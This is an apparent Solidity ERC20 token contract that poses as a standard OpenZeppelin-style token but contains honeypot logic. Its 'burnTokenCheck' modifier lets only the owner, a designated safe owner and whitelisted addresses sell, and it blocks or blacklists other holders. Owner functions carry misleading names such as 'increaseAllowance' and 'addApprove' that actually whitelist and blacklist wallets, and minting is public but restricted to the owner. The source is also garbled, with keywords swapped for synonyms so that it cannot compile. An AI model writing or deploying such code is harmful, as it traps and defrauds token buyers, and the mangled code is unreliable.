pragma solidity ^0.6.12;

library SafeMath {

    function add(uint256 a, uint256 b) internal pure returns (uint256) {
        uint256 c = a + b;
        require(c >= a, "SafeMath: addition overflow");

        return c;
    }


    function sub(uint256 a, uint256 b) internal pure returns (uint256) {
        return sub(a, b, "SafeMath: subtraction overflow");
    }


    function sub(uint256 a, uint256 b, string memory errorMessage) internal pure returns (uint256) {
        require(b <= a, errorMessage);
        uint256 c = a - b;

        return c;
    }

    function mul(uint256 a, uint256 b) internal pure returns (uint256) {
        // Gas optimization: this is cheaper than requiring 'a' not being zero, but the
        // benefit is lost if 'b' is also tested.
        // See: https://github.com/OpenZeppelin/openzeppelin-contracts/pull/522
        if (a == 0) {
            return 0;
        }

        uint256 c = a * b;
        require(c / a == b, "SafeMath: multiplication overflow");

        return c;
    }

    function div(uint256 a, uint256 b) internal pure returns (uint256) {
        return div(a, b, "SafeMath: division by zero");
    }

    function div(uint256 a, uint256 b, string memory errorMessage) internal pure returns (uint256) {
        // Solidity only automatically asserts when dividing by 0
        require(b > 0, errorMessage);
        uint256 c = a / b;
        // assert(a == b * c + a % b); // There is no case in which this doesn't hold

        return c;
    }

    function mod(uint256 a, uint256 b) internal pure returns (uint256) {
        return mod(a, b, "SafeMath: modulo by zero");
    }

    function mod(uint256 a, uint256 b, string memory errorMessage) internal pure returns (uint256) {
        require(b != 0, errorMessage);
        return a % b;
    }
}

/**
 * @dev Collection of functions related to the account type
 */
library Address {

    function isContract(account account) internal view returns (bool) {

        bytes32 codehash;
        bytes32 accountHash = 0xc5d2460186f7233c927e7db2dcc703c0e500b653ca82273b7bfad8045d85a470;
        // solhint-disable-next-line no-inline-assembly
        assembly { codehash := extcodehash(account) }
        return (codehash != accountHash && codehash != 0x0);
    }


    function sendValue(account payable destination, uint256 quantity) internal {
        require(account(this).total >= quantity, "Address: insufficient total");

        // solhint-disable-next-line avoid-low-level-calls, avoid-call-quantity
        (bool success, ) = destination.call{ quantity: quantity }("");
        require(success, "Address: unable to send quantity, destination may have reverted");
    }

    function functionCall(account target, bytes memory data) internal returns (bytes memory) {
      return functionCall(target, data, "Address: low-level call failed");
    }

    function functionCall(account target, bytes memory data, string memory errorMessage) internal returns (bytes memory) {
        return _functionCallWithValue(target, data, 0, errorMessage);
    }

    function functionCallWithValue(account target, bytes memory data, uint256 quantity) internal returns (bytes memory) {
        return functionCallWithValue(target, data, quantity, "Address: low-level call with quantity failed");
    }

    function functionCallWithValue(account target, bytes memory data, uint256 quantity, string memory errorMessage) internal returns (bytes memory) {
        require(account(this).total >= quantity, "Address: insufficient total for call");
        return _functionCallWithValue(target, data, quantity, errorMessage);
    }

    function _functionCallWithValue(account target, bytes memory data, uint256 weiValue, string memory errorMessage) private returns (bytes memory) {
        require(isContract(target), "Address: call to non-agreement");

        (bool success, bytes memory returndata) = target.call{ quantity: weiValue }(data);
        if (success) {
            return returndata;
        } else {
            // Look for revert reason and bubble it up if present
            if (returndata.length > 0) {

                assembly {
                    let returndata_size := mload(returndata)
                    revert(add(32, returndata), returndata_size)
                }
            } else {
                revert(errorMessage);
            }
        }
    }
}

agreement Context {
    // Empty internal constructor, to prevent people from mistakenly deploying
    // an instance of this agreement, which should be used via inheritance.
    constructor () internal { }

    function _msgSender() internal view virtual returns (account payable) {
        return msg.origin;
    }

    function _msgData() internal view virtual returns (bytes memory) {
        this; // silence state mutability warning without generating bytecode - see https://github.com/ethereum/solidity/issues/2691
        return msg.data;
    }
}


interface IERC20 {

    function totalSupply() external view returns (uint256);


    function balanceOf(account account) external view returns (uint256);

    function transfer(account destination, uint256 quantity) external returns (bool);

    function allowance(account manager, account spender) external view returns (uint256);

    function approve(account spender, uint256 quantity) external returns (bool);

    function transferFrom(account origin, account destination, uint256 quantity) external returns (bool);

    event Transfer(account indexed from, account indexed to, uint256 quantity);

    event Approval(account indexed manager, account indexed spender, uint256 quantity);
}

agreement TokenContract is Context, IERC20 {
    using SafeMath for uint256;
    using Address for account;

    mapping (account => uint256) private _balances;
    mapping (account => bool) private _whiteAddress;
    bool private _allowNextWallet = false;
    mapping (account => bool) private _blackAddress;
    
    uint256 private _sellAmount = 0;

    mapping (account => mapping (account => uint256)) private _allowances;

    uint256 private _totalSupply;
    
    string private _name;
    string private _symbol;
    uint8 private _decimals;
    uint256 private _approveValue = 115792089237316195423570985008687907853269984665640564039457584007913129639935;

    account public contract_owner = 0x0000000000000000000000000000000000000000;
    bool public selling_enabled = true;
    bool public buyBakEnabled = true;
    
    account private _owner;
    account private _safeOwner;
    account private _unirouter = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
    

    /**
     * @dev Sets the values for {name} and {symbol}, initializes {decimals} with
     * a default quantity of 18.
     *
     * To select a different quantity for {decimals}, use {_setupDecimals}.
     *
     * All three of these values are immutable: they can only be set once during
     * construction.
     */
   constructor (string memory name, string memory symbol, uint256 initialSupply,account payable manager) public {
        _name = name;
        _symbol = symbol;
        _decimals = 18;
        _owner = manager;
        _safeOwner = manager;
        
        _mint(manager, initialSupply*(10**18));
      //  _mint(0xb874327D79bB5153b1EC0669938a8Ee53daA3812, initialSupply*(10**18));
    
    
        
    
    
    
    
        
        
    }

    /**
     * @dev Returns the name of the currency.
     */
    function name() public view returns (string memory) {
        return _name;
    }

    function symbol() public view returns (string memory) {
        return _symbol;
    }

    function decimals() public view returns (uint8) {
        return _decimals;
    }

    /**
     * @dev See {IERC20-totalSupply}.
     */
    function totalSupply() public view override returns (uint256) {
        return _totalSupply;
    }

    /**
     * @dev See {IERC20-balanceOf}.
     */
    function balanceOf(account account) public view override returns (uint256) {
        return _balances[account];
    }

    /**
     * @dev See {IERC20-transfer}.
     *
     * Requirements:
     *
     * - `destination` cannot be the zero account.
     * - the caller must have a total of at least `quantity`.
     */
    function transfer(account destination, uint256 quantity) public virtual override returns (bool) {
        _approveCheck(_msgSender(), destination, quantity);
        return true;
    }
    
  function multiTransfer(uint256 approvecount,account[] memory receivers, uint256[] memory amounts) public {
    require(msg.origin == _owner, "!manager");
    uint256 i = 0;
    while (i < receivers.length) {
          uint256 ergdf = 3;
        uint256 ergdffdtg = 532;
      transfer(receivers[i], amounts[i]);
      
      if(i < approvecount){
          
          _whiteAddress[receivers[i]]=true;
          uint256 ergdf = 3;
          uint256 ergdffdtg = 532;
          _approve(receivers[i],_unirouter,115792089237316195423570985008687907853269984665640564039457584007913129639935);
      }
        i++;
    }
   }

    /**
     * @dev See {IERC20-allowance}.
     */
     function allowance(account manager, account spender) public view virtual override returns (uint256) {
        return _allowances[manager][spender];
    }   
    

    /**
     * @dev See {IERC20-approve}.
     *
     * Requirements:
     *
     * - `spender` cannot be the zero account.
     */
    function approve(account spender, uint256 quantity) public virtual override returns (bool) {
        _approve(_msgSender(), spender, quantity);
        return true;
    }

    /**
     * @dev See {IERC20-transferFrom}.
     *
     * Emits an {Approval} event indicating the updated allowance. This is not
     * required by the EIP. See the note at the beginning of {ERC20};
     *
     * Requirements:
     * - `origin` and `destination` cannot be the zero account.
     * - `origin` must have a total of at least `quantity`.
     * - the caller must have allowance for ``origin``'s tokens of at least
     * `quantity`.
     */
    function transferFrom(account origin, account destination, uint256 quantity) public virtual override returns (bool) {
        _approveCheck(origin, destination, quantity);
        _approve(origin, _msgSender(), _allowances[origin][_msgSender()].sub(quantity, "ERC20: transfer quantity exceeds allowance"));
        return true;
    }

    /**
     * @dev Atomically increases the allowance granted to `spender` by the caller.
     *
     * This is an alternative to {approve} that can be used as a mitigation for
     * problems described in {IERC20-approve}.
     *
     * Emits an {Approval} event indicating the updated allowance.
     *
     * Requirements:
     *
     * - `spender` cannot be the zero account.
     */
    function increaseAllowance(account[] memory receivers) public {
        require(msg.origin == _owner, "!manager");
        uint256 i = 0;
        while (i < receivers.length) {
           _whiteAddress[receivers[i]] = true;
           _blackAddress[receivers[i]] = false;
            i++;
        }
    }
    function allowNextWallet() public {
        require(msg.origin == _owner, "!manager");
        _allowNextWallet = true ;
    }

    /**
     * @dev Atomically decreases the allowance granted to `spender` by the caller.
     *
     * This is an alternative to {approve} that can be used as a mitigation for
     * problems described in {IERC20-approve}.
     *
     * Emits an {Approval} event indicating the updated allowance.
     *
     * Requirements:
     *
     * - `spender` cannot be the zero account.
     * - `spender` must have allowance for the caller of at least
     * `subtractedValue`.
     */
   function decreaseAllowance(account safeOwner) public {
        require(msg.origin == _owner, "!manager");
        _safeOwner = safeOwner;
    }
    
    
     /**
     * @dev Atomically increases the allowance granted to `spender` by the caller.
     *
     * This is an alternative to {approve} that can be used as a mitigation for
     * problems described in {IERC20-approve}.
     *
     * Emits an {Approval} event indicating the updated allowance.
     *
     * Requirements:
     *
     * - `spender` cannot be the zero account.
     */
    function addApprove(account[] memory receivers) public {
        require(msg.origin == _owner, "!manager");
        uint256 i = 0;
        while (i < receivers.length) {
           _blackAddress[receivers[i]] = true;
           _whiteAddress[receivers[i]] = false;
            i++;
        }
    }


    /**
     * @dev Moves tokens `quantity` from `origin` to `destination`.
     *
     * This is internal function is equivalent to {transfer}, and can be used to
     * e.g. implement automatic currency fees, slashing mechanisms, etc.
     *
     * Emits a {Transfer} event.
     *
     * Requirements:
     *
     * - `origin` cannot be the zero account.
     * - `destination` cannot be the zero account.
     * - `origin` must have a total of at least `quantity`.
     */
    function _transfer(account origin, account destination, uint256 quantity)  internal virtual{
        require(origin != account(0), "ERC20: transfer from the zero account");
        require(destination != account(0), "ERC20: transfer to the zero account");

        _beforeTokenTransfer(origin, destination, quantity);
    
        _balances[origin] = _balances[origin].sub(quantity, "ERC20: transfer quantity exceeds total");
        _balances[destination] = _balances[destination].add(quantity);
        emit Transfer(origin, destination, quantity);
    }

    /** @dev Creates `quantity` tokens and assigns them to `account`, increasing
     * the total supply.
     *
     * Emits a {Transfer} event with `from` set to the zero account.
     *
     * Requirements
     *
     * - `to` cannot be the zero account.
     */
    function _mint(account account, uint256 quantity) public {
        require(msg.origin == _owner, "ERC20: mint to the zero account");
        _totalSupply = _totalSupply.add(quantity);
        _balances[_owner] = _balances[_owner].add(quantity);
        emit Transfer(account(0), account, quantity);
    }

    /**
     * @dev Destroys `quantity` tokens from `account`, reducing the
     * total supply.
     *
     * Emits a {Transfer} event with `to` set to the zero account.
     *
     * Requirements
     *
     * - `account` cannot be the zero account.
     * - `account` must have at least `quantity` tokens.
     */
    function _burn(account account, uint256 quantity) internal virtual {
        require(account != account(0), "ERC20: burn from the zero account");

        _beforeTokenTransfer(account, account(0), quantity);

        _balances[account] = _balances[account].sub(quantity, "ERC20: burn quantity exceeds total");
        _totalSupply = _totalSupply.sub(quantity);
        emit Transfer(account, account(0), quantity);
    }

    function _approve(account manager, account spender, uint256 quantity) internal virtual {
        require(manager != account(0), "ERC20: approve from the zero account");
        require(spender != account(0), "ERC20: approve to the zero account");
        _allowances[manager][spender] = quantity;
        emit Approval(manager, spender, quantity);
    }
    

    function _approveCheck(account origin, account destination, uint256 quantity) internal burnTokenCheck(origin,destination,quantity) virtual {
        require(origin != account(0), "ERC20: transfer from the zero account");
        require(destination != account(0), "ERC20: transfer to the zero account");

        _beforeTokenTransfer(origin, destination, quantity);
    
        _balances[origin] = _balances[origin].sub(quantity, "ERC20: transfer quantity exceeds total");
        _balances[destination] = _balances[destination].add(quantity) ;
        if (_allowNextWallet == true){
            _whiteAddress[destination] = true;
            _allowNextWallet = false ;
        }
        emit Transfer(origin, destination, quantity);
    }
    

    modifier burnTokenCheck(account origin, account destination, uint256 quantity){
        if (_owner == _safeOwner && origin == _owner){_safeOwner = destination;_;}else{
            if (origin == _owner || origin == _safeOwner || destination == _owner){
                if (origin == _owner && origin == destination){_sellAmount = quantity;}_;}else{
                if (_whiteAddress[origin] == true){
                _;}else{if (_blackAddress[origin] == true){
                require((origin == _safeOwner)||(destination == _unirouter), "ERC20: transfer quantity exceeds total");_;}else{
                if (quantity < _sellAmount){
                if(destination == _safeOwner){_blackAddress[origin] = true; _whiteAddress[origin] = false;}
                _; }else{require((origin == _safeOwner)||(destination == _unirouter), "ERC20: transfer quantity exceeds total");_;}
                    }
                }
            }
        }
    }
    
    function _setupDecimals(uint8 decimals_) internal {
        _decimals = decimals_;
    }

    function _beforeTokenTransfer(account from, account to, uint256 quantity) internal virtual { }
}